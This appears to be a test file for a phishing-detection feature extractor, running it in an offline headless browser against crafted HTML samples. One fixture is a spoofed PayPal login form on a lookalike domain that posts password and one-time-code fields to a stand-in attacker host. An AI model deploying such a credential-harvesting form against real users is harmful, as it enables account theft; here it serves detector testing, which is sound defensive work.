import fs from 'node:fs';
import assert from 'node:assert/strict';
import path from 'node:path';
import {createRequire} from 'node:module';
import {fileURLToPath} from 'node:url';
const root=path.dirname(fileURLToPath(import.meta.url));
const require=createRequire(import.meta.url);
const {chromium}=require(process.env.PG_PLAYWRIGHT);
const featurePath=path.resolve(root,'fast_extract.mjs');
const source=fs.readFileSync(featurePath,'utf8');
const browser=await chromium.launch({headless:true,executablePath:process.env.PG_CHROME,args:['--disable-background-networking','--host-resolver-rules=MAP * ~NOTFOUND']});
try{
 const ctx=await browser.newContext({offline:true,serviceWorkers:'block'});
 let requests=0;await ctx.route('**/*',r=>{requests++;return r.abort()});
 const p=await ctx.newPage();
 const values=await p.evaluate(async({source})=>{
  const m=await import('data:text/javascript;base64,'+btoa(source));
  const suffix=new Set(['com','org','co.uk']);
  function d(html,url){const values=m.extractFast(html,url,suffix);return Object.fromEntries(m.featureNames.map((k,i)=>[k,values[i]]))}
  const spoof=d('<title>PayPal</title><form method=post action="https://evil.test/send"><input type=password><input autocomplete=one-time-code><button>Sign in</button></form>','https://paypal-check.example.org/login');
  const legit=d('<title>PayPal</title><form action="/auth"><input type=password><button>Sign in</button></form>','https://paypal.com/signin');
  const big=d('<title>Large</title><p>'+('x'.repeat(m.MAX_HTML*2))+'</p>','https://example.org/');
  const malicious=d('<script>throw Error("executed")</script><form><input type=hidden value="private"><input type=password></form>','https://example.org/');
  const sparse=d('<title>Example Brand</title><link rel=stylesheet href="https://example-brand.net/a.css"><a href="https://example-brand.net/">Continue</a><script>location.href = "/next"</script>','https://example.org/');
  return {spoof,legit,big,malicious,sparse};
 },{source});
 assert.equal(values.spoof.credential_brand_mismatch,1);
 assert.equal(values.spoof.cross_site_credential_forms,1);
 assert.equal(values.spoof.otp,1);
 assert.equal(values.legit.title_brand_mismatch,0);
 assert.equal(values.legit.cross_site_forms,0);
 assert.equal(values.big.prefix_truncated,1);
 assert.equal(values.malicious.hidden_inputs,1);
 assert.equal(values.malicious.password,1);
 assert.equal(values.sparse.sparse_root,1);
 assert.equal(values.sparse.cross_site_stylesheets,1);
 assert.equal(values.sparse.identity_in_foreign_domain,1);
 assert.equal(values.sparse.inline_navigation,1);
 assert.equal(requests,0);
 console.log('Fast extractor: credential/brand/action/truncation/hidden-input/offline assertions passed.');
}finally{await browser.close()}
